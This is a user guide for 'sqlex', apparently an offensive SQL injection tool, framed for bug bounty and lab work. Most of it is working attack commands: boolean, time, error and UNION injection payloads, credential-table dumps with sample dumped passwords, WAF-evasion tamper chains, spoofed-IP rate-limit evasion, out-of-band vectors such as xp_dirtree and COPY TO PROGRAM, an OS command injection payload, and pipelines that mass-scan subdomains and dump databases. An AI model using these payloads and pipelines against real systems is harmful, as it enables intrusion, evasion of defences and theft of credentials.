# sqlex — User Guide

## Table of Contents

1. [Installation](#installation)
2. [Core Concepts](#core-concepts)
3. [Basic Usage](#basic-usage)
4. [Detection Techniques](#detection-techniques)
5. [Enumeration & Data Extraction](#enumeration--data-extraction)
6. [Advanced Injection Control](#advanced-injection-control)
7. [WAF Evasion](#waf-evasion)
8. [Out-of-Band (OOB) Injection](#out-of-band-oob-injection)
9. [Second-Order Injection](#second-order-injection)
10. [Stealth & Rate Limiting](#stealth--rate-limiting)
11. [Reporting & Triage Output](#reporting--triage-output)
12. [Session Resumption](#session-resumption)
13. [Tool Chaining](#tool-chaining)
   - [nuclei → sqlex](#nuclei--sqlex)
   - [subfinder + httpx + sqlex](#subfinder--httpx--sqlex)
   - [katana + sqlex](#katana--sqlex)
   - [ffuf + sqlex](#ffuf--sqlex)
   - [Burp Suite + sqlex](#burp-suite--sqlex)
   - [Full Automated Pipeline](#full-automated-pipeline)
14. [Worked Example: A Live Lab End to End](#worked-example-a-live-lab-end-to-end)
15. [Flag Reference](#flag-reference)

---

## Installation

```sh
go install github.com/SobhanYasami/sqlex/cmd/sqlex@latest
```

Verify:

```sh
sqlex --version   # or just: sqlex
```

---

## Core Concepts

**Injection point** — the parameter sqlex actually injects into. Marked with `*` for explicit control, auto-detected otherwise.

**Vector** — the full SQL fragment including prefix/suffix wrappers: `' AND [INFERENCE]-- -`

**Technique codes**:

| Code | Name | When to use |
| --- | --- | --- |
| `B` | Boolean-based blind | Response differs true/false but no data leaks |
| `E` | Error-based | DB errors reflected in response body |
| `T` | Time-based blind | Fully blind, no visible difference in responses |

**Operators** (how characters are extracted):

| Name | SQL | Speed |
| --- | --- | --- |
| `greater` | `ASCII(SUBSTR(...,pos,1))>mid` | Fast (log₂ n queries/char) |
| `between` | `ASCII(...) NOT BETWEEN 0 AND mid` | Same as greater |
| `in` | `ASCII(...) IN (chunk)` | Fastest on fast links |
| `equal` | `ASCII(...) = val` | Slowest, most compatible |

---

## Basic Usage

### Detect injection

```sh
# GET parameter
sqlex -u "http://target/item?id=1"

# POST form
sqlex -u "http://target/login" -d "user=admin&pass=test"

# JSON body
sqlex -u "http://api.target/search" \
      -d '{"q":"test"}' \
      -H "Content-Type: application/json"

# Cookie parameter
sqlex -u "http://target/dash" --cookie "session=abc; uid=1"
```

### Force a specific parameter

```sh
# Test only 'id', skip everything else
sqlex -u "http://target/item?id=1&page=2" --test-parameter id

# Explicit injection marker — sqlex injects at * only
sqlex -u "http://target/item?id=1*&page=2"
sqlex -u "http://target/item?id=1" --cookie "uid=5*; lang=en"
```

### Load from Burp

Save the raw request from Burp Repeater to a file, then:

```sh
sqlex -r /tmp/req.txt
```

---

## Detection Techniques

### Boolean-based blind

Default. Works when the page differs between true/false conditions — different content length, text, status code.

```sh
sqlex -u "http://target/item?id=1" -t B
```

Tune the comparison signal:

```sh
# Match on specific string present in true response
sqlex -u "http://target/item?id=1" --string "Welcome"

# Match on string absent in true response
sqlex -u "http://target/item?id=1" --not-string "Error"

# Match on HTTP status code
sqlex -u "http://target/item?id=1" --code 200

# Pure text diff (ignore HTML noise)
sqlex -u "http://target/item?id=1" --text-only
```

### Error-based

Fastest extraction. DB error message carries the value directly.

```sh
sqlex -u "http://target/item?id=1" -t E
sqlex -u "http://target/item?id=1" -t BE   # try error first, fall back to boolean
```

### Error-based against a target that truncates its query

Some applications cap the statement they build. The symptom is a parse error that names a
character position and prints a statement cut mid-expression:

```
Unterminated string literal started at position 95 in SQL SELECT * FROM tracking WHERE id =
'' AND 1=CAST((SELECT 1) AS int)                            -'. Expected  char
```

Nothing is wrong with the payload — it was chopped in half before the DBMS saw it. Left
alone, sqlex sends its whole payload set, every one of them comes back as the same parse
error, and the run ends in `not injectable`, which is a fact about the payload length and
not about the target.

**Measure the budget** by padding a payload that works with spaces before its comment,
until it stops working:

```sh
B="https://target"
core="' AND 1=CAST((SELECT 1) AS int)"
for n in 55 60 61 65 70; do
  pad=$(( n - ${#core} - 2 ))
  P="$core$(printf ' %.0s' $(seq 1 $pad))--"
  printf 'total=%s -> ' "${#P}"
  curl -sk "$B/" -H "Cookie: TrackingId=$P" | grep -q 'Unterminated' && echo TRUNCATED || echo ok
done
```

**Give the payload the whole budget.** Whatever already sits in the injected parameter is
spent from the same allowance, so empty it — `--cookie "TrackingId="` rather than
`--cookie "TrackingId=<the real value>"`. On this shape of target that is worth 16-32
characters, which is the difference between fitting and not.

**Then cap the payloads:**

```sh
sqlex -u "https://target/" --cookie "TrackingId=" -t E -b \
      --max-payload-len 60 --banner --current-user --current-db
```

`--max-payload-len` skips anything over the cap instead of sending it, and sqlex picks the
compact per-DBMS vectors — on PostgreSQL, `AND 1=[INFERENCE]::INT`, which leaks a value by
failing to cast it and costs 10 characters of overhead instead of ~120.

Extraction obeys the same cap, and says so when a query cannot fit:

```
error-based extraction failed (2 payload(s) skipped: longer than --max-payload-len 60)
```

That message means the *question* was too long, not that the target refused it — shorten it
(`-C password` alone rather than `-C 'username,password'`, an unqualified table name, a
narrower row range) and run again.

The cap applies to the query the application builds. The error message it prints back is a
separate budget — a 60-character query happily returns a 120-character banner.

Worked end to end in [LAB-26](../lab-writeup/writeups/LAB-26.md).

### Time-based blind

When the page is completely static regardless of query result.

```sh
sqlex -u "http://target/item?id=1" -t T

# Increase sleep to beat high-latency targets
sqlex -u "http://target/item?id=1" -t T --time-sec 8 --timeout 15

# Confirm detection against flaky networks
sqlex -u "http://target/item?id=1" -t T --retries 5
```

### Time-based extraction: making a stopwatch trustworthy

A time channel is the only one where the tool can be *wrong* rather than merely slow, so
three things are worth knowing before a long run.

**One thread. Always.** Many applications serialise sleeping queries: while one request
sits inside `PG_SLEEP`, the next one queues behind it and inherits the wait. Every timing
in an overlapping batch is then inflated — and inflated timings read as "true", so the
inference does not error out, it produces wrong data. sqlex warns when an enumeration
starts on a time vector with `--threads > 1`; take the warning literally.

```sh
sqlex -u "https://target/" --cookie "TrackingId=…" -t T -b --threads 1 --time-sec 2 \
      -D public -T users -C username,password --dump
```

**Size the sleep against the measured noise, not against a rule of thumb.** The
`[SUCCESS]` block prints the baseline it modelled:

```
Evidence : baseline mean=0.60s stddev=0.01s max=0.61s threshold=4.36s; sleep(0) avg 0.55s,
           sleep(5) avg 5.56s, sleep(10) 10.61s — delay scales with the injected value
```

A 0.6 s mean with 0.01 s of jitter leaves room for `--time-sec 2`, and halving the sleep
roughly halves the wall time of the whole dump. A target with a 1.4 s mean and 0.5 s of
jitter does not — leave it at 5, or raise it. Read the numbers off detection, then choose.

**Every character is confirmed.** A binary search cannot detect its own mistake: one
contaminated comparison moves the walk into the wrong half and every later comparison stays
consistent with it, so the output is a plausible character, not an error. On a time vector
sqlex therefore re-asks each character directly — "is position *n* equal to *c*?" — and
accepts it only if that probe delays too. Unconfirmable characters are still returned, but
named:

```
[WARNING] character 5 ('t') could not be confirmed after 3 searches; the value may be wrong
```

That costs one extra request per character, and only on `-t T`; boolean and error
extraction are untouched.

**A slow run narrates itself.** Time-based extraction prints the value as it arrives, so a
30-minute dump is distinguishable from a hung process:

```
[INFO] dump_public_users_password_0: kt9b0kfbuk9eu2 (14/20)
```

Worked end to end in [LAB-27](../lab-writeup/writeups/LAB-27.md) (detection only) and
[LAB-28](../lab-writeup/writeups/LAB-28.md) (full credential dump).

### Force DBMS

Skips fingerprint phase, smaller payload set:

```sh
sqlex -u "http://target/item?id=1" --dbms MySQL
sqlex -u "http://target/item?id=1" --dbms PostgreSQL
sqlex -u "http://target/item?id=1" --dbms "Microsoft SQL Server"
sqlex -u "http://target/item?id=1" --dbms Oracle
```

### When boolean detection falls through

A target that is plainly injectable by hand but comes back as time-based — or not at all —
is worth one run at `-v 3`, which narrates the boolean phase payload by payload:

```sh
sqlex -u "http://target/filter?category=Gifts" -b -t B -v 3
```

```
  [BOOL]  AND 01953=1953           no-split         true=200/7012B false=200/7012B
  [BOOL] ' AND 09143=9143-- wXyW   split            Page Ratio
  [BOOL] ' AND 09143=9143-- wXyW   unfingerprinted  no DBMS probe rendered both the true and the false page
```

Each payload passes three gates, and the trace names the one that rejected it:

| Trace | Meaning | What usually fixes it |
| --- | --- | --- |
| `no-split` | true and false pages are identical | wrong break-out — the prefixes are tried in order, keep reading |
| `unconfirmed` | the split did not reproduce under five control conditions | a noisy page; pin the comparison with `--string` / `--not-string` / `--code`, or `--text-only` |
| `unfingerprinted` | the split is real but no DBMS probe rendered both pages | force it with `--dbms`; on a very small page the similarity floor is tight |

A confirmed split that is thrown away at the fingerprint gate is the expensive case: the
run silently falls through to time-based and costs several times what it should. `-v 3`
is what makes that visible — the finding that motivated it is
[FIXES #21](../lab-writeup/FIXES.md).

---

## Enumeration & Data Extraction

Enumeration only runs after a vulnerability is confirmed.

### Fingerprint the server

```sh
sqlex -u "http://target/item?id=1" \
      --banner --current-user --current-db --hostname
```

### Databases → Tables → Columns → Dump

```sh
# 1. List databases
sqlex -u "http://target/item?id=1" --dbs

# 2. List tables in target DB
sqlex -u "http://target/item?id=1" -D shopdb --tables

# 3. List columns in target table
sqlex -u "http://target/item?id=1" -D shopdb -T users --columns

# 4. Dump everything
sqlex -u "http://target/item?id=1" -D shopdb -T users --dump

# 5. Dump specific columns only
sqlex -u "http://target/item?id=1" -D shopdb -T users \
      -C "username,password,email" --dump

# 6. Paginate large tables (rows 51–100)
sqlex -u "http://target/item?id=1" -D shopdb -T orders \
      --dump --start 51 --stop 100
```

`-D` is optional. Left out, sqlex reads the database the connection is already on and
says which one it picked, the way an unqualified table name resolves in any client:

```
[INFO] no -D given, using current database 'public'
[INFO] table 'public.users' has 3 entries
```

Pass `-D` when the data you want lives in another database on the same server, or when
you want the run pinned to a name rather than to whatever the app happens to connect as.

### Column count for a UNION attack

A `UNION` only parses when both sides project the same number of columns, so the first
step of any UNION attack is finding that number. `--union-cols` does it:

```sh
sqlex -u "http://target/filter?category=Gifts" -b --union-cols
```

```
[INFO] query returns 3 columns
[INFO] confirmed by both ramps: UNION SELECT padding = 3, highest in-range ORDER BY ordinal = 3
[INFO] union payload: ' UNION SELECT NULL,NULL,NULL--
```

Two independent ramps run, and the answer is only reported as confirmed when they agree:

- **UNION ramp** — widen `UNION SELECT NULL,NULL,…` until the query parses. The first
  width that parses is the column count. This is the direct evidence: that payload is the
  one that actually returns the extra row.
- **ORDER BY ramp** — climb `ORDER BY 1`, `ORDER BY 2`, … until an ordinal is out of
  range. The last in-range ordinal is the column count.

They fail differently, which is the point of running both: `ORDER BY` gets through some
filters that block the word `UNION`, and a back end that tolerates any ordinal will
mislead the `ORDER BY` ramp while the `UNION` ramp stays honest. A disagreement is
printed as a warning rather than averaged away, and `UNION` wins because it is the ramp
whose payload returns data.

`-v 2` shows every probe and why each one was rejected:

```
  [PROBE] ' UNION SELECT NULL--                          HTTP 500   5548 bytes  rejected (HTTP 500)
  [PROBE] ' UNION SELECT NULL,NULL--                     HTTP 500   5548 bytes  rejected (HTTP 500)
  [PROBE] ' UNION SELECT NULL,NULL,NULL--                HTTP 200   8195 bytes  accepted
  [PROBE] ' ORDER BY 1--                                 HTTP 200   8119 bytes  accepted
  [PROBE] ' ORDER BY 4--                                 HTTP 500   5548 bytes  rejected (HTTP 500)
```

A probe is rejected on a status code the base request did not return, on a DBMS error
signature in the body, or — on targets that swallow their errors and answer 200 with an
empty result set — on resembling the known-false page rather than the known-true one.
The payload is stripped out of the body before the error signatures are matched, so a
target that echoes the injected value back does not match on its own `SELECT`.

### Which column carries text

A width proved with `NULL`s carries nothing — `NULL` fits every column type, which is why
it works for counting. To move data you need a column whose type accepts a string *and*
which the application renders. `--union-char` finds it (and runs the count itself, so
`--union-cols` is implied):

```sh
sqlex -u "http://target/filter?category=Gifts" -b --union-char
```

```
[INFO] query returns 3 columns
[INFO] column 2 carries string data (value 'kQmWfa' rendered in the response)
[INFO] union payload: ' UNION SELECT NULL,'kQmWfa',NULL--
```

It walks the columns, putting a string literal in one position at a time and `NULL` in the
rest, and sorts each position into one of three outcomes:

| Outcome | Meaning |
| --- | --- |
| `visible` | the query parsed **and** the value came back in the body — usable |
| `parsed` | the column's type took the string, but the application never printed it |
| `rejected` | the query did not run: the column is not string-compatible |

The `parsed`-but-not-`visible` distinction is the one that matters in practice. A numeric
primary key sitting in the projection will happily accept a string on a lenient back end,
and a payload built on it produces a perfectly valid query that returns nothing you can
see. Those positions are reported separately and never offered as the answer.

`--union-value` pins the string instead of generating a random token, for when something
outside the tool has to recognise it:

```sh
sqlex -u "http://target/filter?category=Gifts" -b --union-char --union-value 'yZPgAd'
```

`-v 2` shows every position:

```
  [PROBE] col 1  ' UNION SELECT 'yZPgAd',NULL,NULL--    HTTP 500   2572 bytes  rejected (HTTP 500)
  [PROBE] col 2  ' UNION SELECT NULL,'yZPgAd',NULL--    HTTP 200   5192 bytes  visible
  [PROBE] col 3  ' UNION SELECT NULL,NULL,'yZPgAd'--    HTTP 500   2572 bytes  rejected (HTTP 500)
```

Costs one request per column on top of the count.

### Reading a table through the UNION

`--union-dump` is the step that returns data. Given a table and columns it reads every row
out through the text column, in **one request**:

```sh
sqlex -u "http://target/filter?category=Pets" -b --union-dump -T users -C 'username,password'
```

```
[INFO] union payload: ' UNION SELECT 'GuSILK'||COALESCE(CAST(username AS TEXT),'')||'HOroRU'||COALESCE(CAST(password AS TEXT),'')||'GuSILK',NULL FROM users--

[INFO] dumping table 'users' (3 rows)

+---------------+----------------------+
| username      | password             |
+---------------+----------------------+
| administrator | jf5ilht1amqhdwu1xsi7 |
| carlos        | 0yydft2kr04fooiauadp |
| wiener        | ul33xy4wgvw4dldumj62 |
+---------------+----------------------+
[INFO] 3 rows read through column 1 in a single request
```

It implies `--union-char`, which implies `--union-cols`, so one flag runs all three steps.
Rows also land in the session CSV, the same as a blind `--dump`.

**This is not inference.** Every other extraction path in sqlex costs roughly one request
per bit; a UNION returns the whole table in one response. When a UNION is available, prefer
it — the difference on a small credentials table is three orders of magnitude:

| Path | Same 3 rows × 2 columns |
| --- | --- |
| `--union-dump` | 1 request |
| blind `--dump` | several hundred requests |

The named columns are concatenated into the usable text column, fenced between a random
marker, and recovered from the body by that marker rather than by parsing the page — so it
does not matter how the application renders the row. Per back end, the concatenation is
`||` (PostgreSQL, Oracle), `CONCAT()` (MySQL) or `+` (SQL Server), and every column is cast
to text and `COALESCE`d, because on most back ends one `NULL` field would otherwise
annihilate the whole row rather than show as blank.

Caveats:

- `-T` and `-C` are required; `--union-dump` reads what you name, not the whole schema. Use
  the blind `--tables`/`--columns` first if you do not know them.
- If a value happens to contain the random separator the row cannot be split, and those
  rows are counted and reported rather than mis-split.
- A column that `--union-char` reports as `parsed` but not `visible` cannot carry a dump
  either; the first `visible` column is used.

### When it refuses

A ramp only counts if it actually found a boundary. If every `ORDER BY` ordinal up to the
ceiling is accepted, the ramp measured nothing and the count is withheld rather than
reported as the ceiling:

```
[WARNING] --union-cols: no column count up to 30
[WARNING] every ORDER BY ordinal was accepted, so the ramp never found a boundary; the ordinal is probably being parsed as an expression, not a column position
[HINT] the confirmed vector ends with "", not a comment: the rest of the original statement still follows the injection point and no UNION will parse ahead of it. Retry with --suffix '-- ' (or '#').
```

That is the common case and the hint is usually the fix. When the injection point has more
of the statement after it — `WHERE id = <inj> AND released=1` — a `UNION` spliced in ahead
of the trailing clause will not parse at any width, and MySQL reads `ORDER BY 16 AND
released=1` as ordering by an *expression*, so no ordinal is ever out of range. Forcing a
comment terminator cuts the tail off and both ramps start measuring:

```sh
sqlex -u "http://target/product?id=1" -b --union-cols --suffix '-- '
```

`--union-cols-max` bounds both ramps (default 30). Notes:

- The break-out and comment come from the confirmed injection vector, so `--union-cols`
  runs after detection and needs no `--prefix`/`--suffix` of its own.
- On Oracle the padding is emitted as `UNION SELECT NULL,… FROM DUAL`, because a bare
  `SELECT` is a syntax error there.
- It needs no boolean oracle, so it still works on a target where detection only
  produced a time-based vector and inference would be too slow to be worth running.
- `--union-cols`, `--union-char` and `--union-dump` are the three steps of a UNION attack:
  how wide the query is, which slot takes a string, and what comes back through it. The
  inferential techniques under `-t` are unrelated and still the only option when the query
  results are not returned in the response.

### Speed up extraction

```sh
# Parallel character extraction (8 goroutines)
sqlex -u "http://target/item?id=1" -D shopdb -T users --dump --threads 8

# Force fastest operator
sqlex -u "http://target/item?id=1" --fetch-using between --threads 8 --dump \
      -D shopdb -T users
```

### Full one-shot recon

```sh
sqlex -u "http://target/item?id=1" \
      --banner --current-user --current-db --hostname \
      --dbs --batch --random-agent --threads 4
```

---

## Advanced Injection Control

### Prefix / Suffix

When the injection point is inside quotes, parentheses, or a subquery:

```sh
# Value inside single quotes: id='1'
sqlex -u "http://target/item?id=1" --prefix "'" --suffix "-- -"

# Inside double quotes and parentheses: WHERE id=("1")
sqlex -u "http://target/item?id=1" --prefix "')" --suffix "-- -"

# Second-order / stacked context
sqlex -u "http://target/item?id=1" --prefix "';SELECT 1-- " --suffix ""
```

### Encoding and WAF bypass

```sh
# Skip URL encoding (WAF decodes twice)
sqlex -u "http://target/item?id=1" --skip-urlencode

# Keep specific chars unencoded (e.g. space → %20 but keep commas)
sqlex -u "http://target/item?id=1" --safe-chars ","

# Route through Burp for manual WAF analysis
sqlex -u "http://target/item?id=1" --proxy http://127.0.0.1:8080
```

### Rate limiting / IDS evasion

```sh
# 2-second delay between requests
sqlex -u "http://target/item?id=1" --delay 2

# Random User-Agent per request
sqlex -u "http://target/item?id=1" --random-agent

# Mobile UA fingerprint
sqlex -u "http://target/item?id=1" --mobile
```

### Header injection

```sh
sqlex -u "http://target/" \
      -H "X-Forwarded-For: 1.2.3.4*" \
      -H "User-Agent: Mozilla/5.0"
```

Placing `*` in a header value forces sqlex to test that header as injection point.

---

## WAF Evasion

Nearly every in-scope bounty target sits behind a CDN/WAF. Untampered payloads
get a 403 on the first probe, and the run reports "not injectable" — a false
negative that looks exactly like a clean target.

### Identify what is in front of you

```sh
sqlex -u "https://target/item?id=1" --identify-waf -b
```

sqlex fingerprints the product from a baseline request plus a deliberately
noisy probe (block pages are where WAFs identify themselves), covering
Cloudflare, Akamai, Imperva, AWS WAF, F5 BIG-IP, Sucuri, ModSecurity,
Wordfence, Barracuda, FortiWeb, NetScaler, Azure, Cloud Armor, Fastly,
DDoS-Guard, Reblaze, Wallarm, Radware and more. An unbranded block page is
still reported as "unknown WAF/IPS" so you know to switch tactics.

Skip the extra request with `--skip-waf`.

### Let sqlex pick the tamper chain

```sh
sqlex -u "https://target/item?id=1" --auto-tamper -b
```

The detected product selects a chain known to work against it. sqlex prints
the chain it chose, and every finding records which transformations were
needed — useful in the report itself, because "the WAF blocked it" is a common
triage rebuttal.

### Pick the chain yourself

```sh
sqlex --list-tampers                       # 47 scripts with DBMS notes
sqlex -u "https://t/x?id=1" --tamper space2comment,randomcase,between
```

Tampers apply left to right, after payload rendering and before URL encoding,
so each one sees real SQL. They are quote-aware: string literals and existing
`%XX` escapes are never rewritten.

Chains that earn their keep:

| Situation | Chain |
| --- | --- |
| Cloudflare, generic keyword filters | `space2comment,randomcase,symboliclogical,between` |
| ModSecurity / OWASP CRS on MySQL | `modsecurityversioned,space2comment,randomcase` |
| Imperva | `space2comment,randomcase,versionedmorekeywords,between,charencode` |
| IIS / ASP.NET stacks | `charunicodeencode,randomcase,percentage` |
| Filters that strip keywords once | `nonrecursivereplacement` |
| Filters keyed on `>` or `=` | `between`, `greatest`, `equaltolike` |
| GBK/multibyte backends | `unmagicquotes` |

> `space2plus` emits a literal `+`, which URL encoding turns into `%2B`. Pair
> it with `--skip-urlencode` or it will have no effect.

---

## Out-of-Band (OOB) Injection

When true and false responses are byte-identical and the endpoint is too noisy
for timing, inference is dead — but the database can still be made to talk to
you directly. An OOB hit is also the strongest evidence a report can carry: it
proves the back-end executed your SQL, with no inference step for a triager to
argue with.

```sh
# Public interactsh servers, auto-registered
sqlex -u "https://target/item?id=1" -t O -b

# Self-hosted interactsh
sqlex -u "https://target/item?id=1" -t O --oast-server oast.mydomain.com --oast-token TOKEN

# Burp Collaborator (or any domain you watch yourself)
sqlex -u "https://target/item?id=1" -t O --oast-domain abc123.oastify.com
```

Each payload gets its own DNS label, the whole batch is fired, and sqlex then
waits once (`--oast-timeout`, default 25s) and maps any callback back to the
payload that caused it. Vectors cover MySQL (`LOAD_FILE` UNC, `INTO OUTFILE`),
MSSQL (`xp_dirtree`, `xp_fileexist`, `fn_xe_file_target_read_file`,
`OPENROWSET`), Oracle (`UTL_INADDR`, `UTL_HTTP`, `DBMS_LDAP`, and the
`XMLTYPE`/XXE trick that ignores network ACLs) and PostgreSQL
(`COPY ... TO PROGRAM`, `dblink`, `lo_import`). Each vector's privilege and
platform prerequisites are printed with the finding.

With `--oast-domain`, sqlex cannot poll for you: it delivers the payloads and
tells you to check your collaborator.

### Reading a silent OOB run

Silence on an OOB run has three very different causes, and the run tells you which
one you are looking at before it tests anything:

```
[INFO] OOB domain: ihjq1134en8860ykctidogf8zhajmv60g.oast.pro
[INFO] OOB channel verified: a lookup from this host reached the collaborator
```

That line is a self-test — sqlex resolves a unique subdomain of its own domain and
waits for that lookup to come back through the poll API. It costs one DNS query, and
it is what makes a later silence meaningful:

| What you see | What it means |
| --- | --- |
| `channel verified` then `no payload-labelled callback` | A real negative: the target made no outbound request for any vector tried. |
| `channel self-test produced no callback` | Inconclusive. The collaborator is unreachable or filtered from *your* network; the target was never given a fair test. |
| `N unrelated lookup(s) of the collaborator domain` | Callbacks arrived but none carried a label sqlex sent, so none of them came from a payload. `-v 2` lists them. |

That last line is the normal state of a shared collaborator domain, not a hint: public
resolvers probe these domains constantly, service lookups such as `_.<domain>` show up on
their own, and the run's own channel self-test is filtered out before the count. Only a
callback carrying one of the run's payload labels is treated as a finding.

Some environments will not let you use the public servers at all. Lab and CTF targets in
particular are often allowed to reach only one blessed collaborator domain — see
[LAB-30](../lab-writeup/writeups/LAB-30.md), where every payload delivers, the channel
self-test passes, and the target still never calls out — to three independent collaborator
services, across every vector and both DNS-only and HTTP shapes. In that situation
`--oast-domain <your-collaborator>` is the flag: sqlex sends the payloads and you watch the
callbacks yourself.

> OOB proves execution but does not extract data on its own — run `-t B`, `E`
> or `T` for enumeration.

---

## Second-Order Injection

The payload is stored by one request and executed later, when a different page
renders it. Detection has to look at the second response.

```sh
sqlex -u "https://target/profile/update?nickname=bob" \
      --second-url "https://target/profile/view" \
      -t B -b
```

Every injected request is followed by a fetch of `--second-url`, and all
comparisons — page diffing *and* timing — are made against that response. The
generated report states explicitly that the injection is second-order, which
is the detail triagers most often need spelled out.

---

## Stealth & Rate Limiting

Getting your source IP banned mid-engagement costs more time than any scan
saves.

```sh
# Slow, jittered, IP-rotating
sqlex -u "https://target/item?id=1" --stealth -b

# Manual pacing
sqlex -u "https://target/item?id=1" --delay 1 --delay-jitter 2 --random-ip
```

- `--delay-jitter N` adds a random 0–N seconds on top of `--delay`, so request
  timing does not look machine-generated.
- `--random-ip` spoofs `X-Forwarded-For`, `X-Real-IP`, `True-Client-IP`,
  `CF-Connecting-IP` and friends per request. Many app-level rate limiters key
  on these before the socket address. Headers you set yourself are never
  overwritten.
- Blocked responses (403/406/419/429/503) trigger exponential backoff that
  decays again on success, and `Retry-After` is honoured when the target sends
  it.
- After a run of consecutive blocks the circuit breaker opens and the scan
  stops with an explanation, rather than hammering a WAF that has already made
  up its mind.

The run summary reports total requests, blocked responses and rate-limit hits.

---

## Reporting & Triage Output

```sh
sqlex -u "https://target/item?id=1" -b \
      --output-json findings.jsonl \
      --report sqli-target.md
```

- `--output-json` appends one JSON object per finding: target, parameter,
  technique, DBMS, payload, tamper chain, WAF, confidence, evidence, CVSS, CWE,
  request count and a ready-to-run curl PoC. Append-only, so it accumulates
  across a whole target list.
- `--report` writes a submission-ready markdown report: summary, reproduction
  steps, impact, remediation, and — for boolean and time-based findings — a
  matched **control request** with the condition flipped false. A boolean-blind
  report is only convincing as a pair.
- Every finding also prints its curl PoC to the terminal.

Exit codes: `0` a finding was confirmed, `2` nothing found, `1` an error. That
makes sqlex usable directly in a pipeline conditional:

```sh
if sqlex -u "$url" -b --output-json findings.jsonl >/dev/null 2>&1; then
  notify "SQLi confirmed: $url"
fi
```

### Confidence and false positives

Findings are only reported after differential confirmation, and time-based
detection first models the endpoint's latency noise (`--time-samples`, default
3 baseline requests). A payload must clear `mean + 3σ` *and* the slowest clean
response plus 75% of the requested sleep, survive an alternating 0/S/0/S
differential test, and scale when the sleep is doubled. Endpoints too noisy to
judge are refused outright with the measured numbers, instead of being reported
as vulnerable:

```
[WARNING] endpoint too noisy for time-based detection (baseline mean=4.05s
stddev=1.70s max=5.89s threshold=9.15s); raise --time-sec above 10s or use
another technique
```

### What a clean result does and does not mean

`no injectable parameters found` means *no SQL injection was found in the parameters
tested*. It is not a statement about the endpoint's security, and it is not a statement
about any other bug class — sqlex has no OS command injection, SSTI, XXE or deserialisation
technique, so an endpoint vulnerable to one of those is silent to it by construction.

[LAB-29](../lab-writeup/writeups/LAB-29.md) is the worked case: a feedback form that pastes
the `email` field straight into a shell command. `x||sleep 5||` delays the response by 5.6
seconds and `x||whoami>/var/www/images/out.txt||` writes the answer to disk — while sqlex
runs 483 requests against the same parameter and correctly reports nothing, because there is
no SQL there to find.

That endpoint also shows why the finding rules are strict rather than convenient. A quoted
payload makes the *shell* command fail, so the application answers `500` with a short error
body — the exact shape a "500 on a quoted payload means error-based SQLi" heuristic reports
as a confirmed finding. sqlex requires a known DBMS error pattern or its marker in
delimited form before it calls an error a finding, so it stays quiet.

Before writing an endpoint off, check what was actually tested: the `[INFO] testing …` lines
name each parameter, and `--test-parameter`, `--level`, `-r` (a full request from Burp) and
`--technique` all change the surface that was covered.

---

## Session Resumption

sqlex stores injection fingerprints and partial extraction results under `~/.sqlex/<host>/<hash>/session.sqlite`.

```sh
# First run — detects injection, starts dump, interrupted at row 40
sqlex -u "http://target/item?id=1" -D shopdb -T users --dump

# Re-run same command — resumes from row 41, skips re-detection
sqlex -u "http://target/item?id=1" -D shopdb -T users --dump

# Ignore cached characters, re-extract (injection fingerprint kept)
sqlex -u "http://target/item?id=1" -D shopdb -T users --dump --fresh-queries

# Nuke everything, start completely fresh
sqlex -u "http://target/item?id=1" --flush-session --dbs
```

Dump output is saved as CSV under `~/.sqlex/<host>/<hash>/dump/<db>/<table>.csv`.

---

## Tool Chaining

### nuclei → sqlex

Nuclei finds SQLi-vulnerable endpoints; sqlex exploits them.

**sqlex nuclei template** — save as `~/.config/nuclei/templates/sqlex-feed.yaml`:

```yaml
id: sqlex-feed

info:
  name: SQLi candidate for sqlex
  author: you
  severity: high

http:
  - method: GET
    path:
      - "{{BaseURL}}"
    matchers:
      - type: regex
        part: body
        regex:
          - "SQL syntax|mysql_fetch|ORA-[0-9]{5}|pg_query|sqlite3_exec"
          - "You have an error in your SQL"
          - "Unclosed quotation mark"
          - "quoted string not properly terminated"
```

**Pipeline**:

```sh
# 1. Run nuclei sqli templates against a target list
nuclei -l targets.txt \
       -t ~/nuclei-templates/vulnerabilities/generic/sql-injection.yaml \
       -t ~/nuclei-templates/vulnerabilities/other/sqli-error-based.yaml \
       -o nuclei-sqli.txt -silent

# 2. Extract URLs from nuclei output → feed to sqlex
grep "sqli\|sql-injection" nuclei-sqli.txt \
  | awk '{print $NF}' \
  | sort -u > sqli-candidates.txt

# 3. Run sqlex against each candidate
while IFS= read -r url; do
  echo "[*] Testing: $url"
  sqlex -u "$url" --dbs --batch --random-agent --threads 4 2>&1 \
    | tee -a sqlex-results.txt
done < sqli-candidates.txt
```

**Parallel version** (xargs, 5 concurrent):

```sh
cat sqli-candidates.txt | xargs -P 5 -I{} \
  sqlex -u "{}" --banner --current-db --batch --random-agent
```

---

### subfinder + httpx + sqlex

Full subdomain-to-exploit pipeline:

```sh
# 1. Enumerate subdomains
subfinder -d target.com -silent -o subs.txt

# 2. Probe live hosts, keep only 200/301/302 with response body
httpx -l subs.txt -mc 200,301,302 -silent \
      -path "/index.php?id=1" \
      -o live-with-params.txt

# 3. Detect injection across all live endpoints
while IFS= read -r url; do
  sqlex -u "$url" -t BE --batch --random-agent --threads 4 \
        --current-db 2>&1 | grep -E "SUCCESS|current database" \
    && echo "$url" >> confirmed-sqli.txt
done < live-with-params.txt

# 4. Dump from confirmed targets
while IFS= read -r url; do
  sqlex -u "$url" --dbs --batch --threads 8 2>&1
done < confirmed-sqli.txt
```

---

### katana → sqlex

katana crawls and surfaces parameterised URLs; sqlex tests them.

```sh
# 1. Crawl target, output only URLs with query params
katana -u "http://target.com" -d 4 -jc -ef css,png,jpg,svg \
       -o katana-urls.txt -silent

grep "?" katana-urls.txt | sort -u > param-urls.txt

# 2. Feed to sqlex
while IFS= read -r url; do
  sqlex -u "$url" -t BE --batch --random-agent \
        --current-db 2>&1 | tee -a sqlex-scan.log
done < param-urls.txt

# 3. Extract confirmed hits
grep "SUCCESS" sqlex-scan.log
```

---

### ffuf + sqlex

ffuf fuzzes for injectable endpoints; sqlex exploits confirmed ones.

```sh
# 1. Find endpoints that behave differently with SQLi markers
ffuf -u "http://target/FUZZ?id=1'" \
     -w /usr/share/seclists/Discovery/Web-Content/common.txt \
     -mc 200 -fs 0 \
     -o ffuf-sqli-candidates.json -of json

# 2. Parse ffuf output → URLs
jq -r '.results[].url' ffuf-sqli-candidates.json > endpoints.txt

# 3. Test each
while IFS= read -r url; do
  # strip the injected quote, let sqlex handle it
  clean="${url%\'}"
  sqlex -u "$clean" -t BE --batch --dbs 2>&1
done < endpoints.txt
```

---

### Burp Suite + sqlex

**Workflow**: Burp intercepts → save raw request → sqlex exploits.

```sh
# In Burp Repeater: right-click → "Save item" → /tmp/burp-req.txt

# Test saved request
sqlex -r /tmp/burp-req.txt -t BE --batch

